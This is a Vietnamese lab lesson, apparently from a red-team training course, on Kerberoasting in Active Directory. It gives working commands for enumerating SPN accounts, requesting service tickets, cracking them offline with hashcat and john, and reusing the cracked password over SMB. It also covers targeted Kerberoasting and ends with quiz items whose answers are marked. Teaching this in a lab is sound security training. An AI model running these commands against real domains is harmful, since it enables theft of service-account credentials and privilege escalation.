# 5. Kerberoasting

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu vì sao bất kỳ user nào cũng xin được service ticket mã bằng hash của service account, và crack nó để lấy mật khẩu service account.

**Lab:** `RTA.LAB`. Tài khoản `svc_sql` có SPN. **Flag:** `RTA{spn_tren_user_thuong}`

</div>

## Hiểu: cơ chế

Nhắc lại từ [bài nền tảng](/active-directory/nen-tang#chi-tiet-2-service-ticket-ma-bang-hash-service-account-cho-kerberoasting): khi bạn xin một service ticket (ST) cho một SPN, DC mã hóa ST bằng **khóa của tài khoản sở hữu SPN đó** — và khóa này dẫn xuất từ *mật khẩu* của tài khoản.

Hai sự thật kết hợp lại tạo thành lỗ hổng:

1. **Bất kỳ user đã xác thực nào cũng xin được ST cho bất kỳ SPN nào.** Đây là hành vi *bình thường* của Kerberos — dịch vụ cần cấp vé cho mọi người dùng hợp lệ. DC không hỏi "bạn có quyền dùng dịch vụ này không" ở bước cấp vé.
2. **Nhiều service account dùng mật khẩu do con người đặt** (vì ai đó tạo tài khoản và gõ mật khẩu), lại hiếm khi đổi và thường *không* tuân thủ chính sách độ dài như tài khoản máy.

Vậy nên: bạn (user thường) xin ST cho `MSSQLSvc/...`, lấy phần mã hóa, mang về crack offline để lộ mật khẩu service account. Nếu service account đó có quyền cao (rất hay gặp), bạn vừa leo một bậc lớn.

Đặc biệt nguy hiểm khi service account ở trong nhóm quyền cao, vì mật khẩu yếu + quyền cao = thảm họa.

## Làm

### Bước 1 — Tìm tài khoản có SPN

```bash
# Liệt kê user (không phải máy) có servicePrincipalName
nxc ldap 10.77.40.10 -u hoc.vien -p Welcome2026 --kerberoasting kerb.txt
```

Hoặc bằng ldapsearch để *thấy* SPN:

```bash
ldapsearch -x -LLL -H ldap://10.77.40.10 -D hoc.vien@rta.lab -w Welcome2026 \
  -b DC=rta,DC=lab '(&(servicePrincipalName=*)(!(objectClass=computer))(!(cn=krbtgt)))' \
  sAMAccountName servicePrincipalName
```

Trên lab: `svc_sql` có SPN `MSSQLSvc/db01.rta.lab:1433`. Nó là một *user thường* mang SPN — đúng mẫu nguy hiểm.

### Bước 2 — Xin service ticket và lấy hash

Trên Windows AD thật, một lệnh là xong:

```bash
# Trên Windows AD: xin ST cho mọi SPN và xuất hash hashcat
GetUserSPNs.py rta.lab/hoc.vien:Welcome2026 -dc-ip 10.77.40.10 -request -outputfile kerb.txt
```

::: warning Lab Samba: lấy vé qua kint + bộ chuyển đổi
KDC Samba từ chối cách `GetUserSPNs.py -request` gửi yêu cầu, nên trên lab ta lấy vé bằng Kerberos chuẩn rồi đổi định dạng:
```bash
echo Welcome2026 | kinit hoc.vien          # lấy TGT
kvno MSSQLSvc/db01.rta.lab:1433            # xin ST cho SPN (vé vào credential cache)
python ve-sang-hash.py svc_sql > kerb.txt  # đổi vé trong cache sang định dạng hashcat
```
Kết quả `kerb.txt` giống hệt thứ `GetUserSPNs.py` tạo ra trên Windows. Script `ve-sang-hash.py` có sẵn trong container attacker.
:::

### Bước 3 — Crack offline

```bash
# etype 23 (RC4) → hashcat mode 13100
hashcat -m 13100 kerb.txt wordlist.txt
# AES256 (etype 18) → mode 19700 ; AES128 (etype 17) → mode 19600
john --format=krb5tgs --wordlist=wordlist.txt kerb.txt
```

Trên lab, `svc_sql` crack ra `P@ssw0rd123`. Dùng nó đọc share `sql`:

```bash
smbclient '//10.77.40.10/sql' -U 'RTA\svc_sql' --password='P@ssw0rd123' -c 'get flag.txt -'
```

Flag: `RTA{spn_tren_user_thuong}`. Và quan trọng hơn flag: `svc_sql` sẽ là bàn đạp cho [bài ACL](/active-directory/acl).

::: tip Targeted Kerberoasting
Nếu bạn có quyền ghi thuộc tính `servicePrincipalName` của một tài khoản (qua [ACL](/active-directory/acl)), bạn có thể *tự gán* một SPN tạm cho tài khoản đó, kerberoast, rồi xóa SPN đi. Cho phép roast cả tài khoản vốn không có SPN.
:::

## Chứng minh

Lấy `RTA{spn_tren_user_thuong}`.

**Câu hỏi vì sao:** Vì sao Kerberoasting được coi là hành vi *bình thường* dưới góc nhìn của DC, khiến nó khó phát hiện?

::: details Đáp án
Vì xin service ticket là việc mọi user hợp lệ làm liên tục trong hoạt động bình thường — đó là cách Kerberos cấp quyền truy cập dịch vụ. DC không phân biệt được "xin vé để dùng dịch vụ" với "xin vé để crack offline": cả hai đều là TGS-REQ hợp lệ. Việc crack diễn ra *offline*, trên máy kẻ tấn công, nên DC không bao giờ thấy. Dấu vết duy nhất là một số bất thường trong *mẫu* yêu cầu (xem [phòng thủ](/active-directory/phong-thu)), chứ không phải một sự kiện "sai" rõ ràng.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Vì sao service ticket được mã bằng hash của service account, chứ không phải của bạn?</p>
<ul class="mcq-opts">
<li>Vì bạn không có hash</li>
<li data-correct="true">Vì theo thiết kế Kerberos, ST mã bằng khóa của tài khoản sở hữu SPN để dịch vụ giải mã được</li>
<li>Vì DC chọn ngẫu nhiên</li>
<li>Vì bạn là admin</li>
</ul>
<div class="mcq-exp">

Chính điểm này cho phép crack offline để lộ mật khẩu service account.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Vì sao bất kỳ user đã xác thực nào cũng kerberoast được?</p>
<ul class="mcq-opts">
<li data-correct="true">Vì xin ST cho bất kỳ SPN nào là hành vi bình thường; DC không kiểm tra quyền ở bước cấp vé</li>
<li>Vì mọi user là admin</li>
<li>Vì service account luôn tắt pre-auth</li>
<li>Vì DC gửi hash cho mọi người</li>
</ul>
<div class="mcq-exp">

Đây là lý do Kerberoasting khó phát hiện: nó trông như hoạt động Kerberos bình thường.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. hashcat mode nào cho RC4 (etype 23) và AES256 (etype 18)?</p>
<ul class="mcq-opts">
<li>18200 và 13100</li>
<li>0 và 100</li>
<li data-correct="true">13100 (RC4) và 19700 (AES256)</li>
<li>1000 và 1800</li>
</ul>
<div class="mcq-exp">

RC4 → 13100; AES128 → 19600; AES256 → 19700. (18200 là AS-REP.)

</div>
</div>

<div class="mcq">
<p class="mcq-q">4. "Targeted Kerberoasting" khác Kerberoasting thường ở chỗ nào?</p>
<ul class="mcq-opts">
<li>Nó nhắm nhiều SPN cùng lúc</li>
<li data-correct="true">Nó tự gán một SPN tạm cho tài khoản (qua quyền ghi) rồi roast, rồi xóa SPN</li>
<li>Nó không cần crack</li>
<li>Nó chỉ chạy trên Linux</li>
</ul>
<div class="mcq-exp">

Cho phép roast cả tài khoản vốn không có SPN, nếu bạn có GenericWrite trên nó.

</div>
</div>

→ Tiếp theo: [6. Lạm dụng ACL](/active-directory/acl)
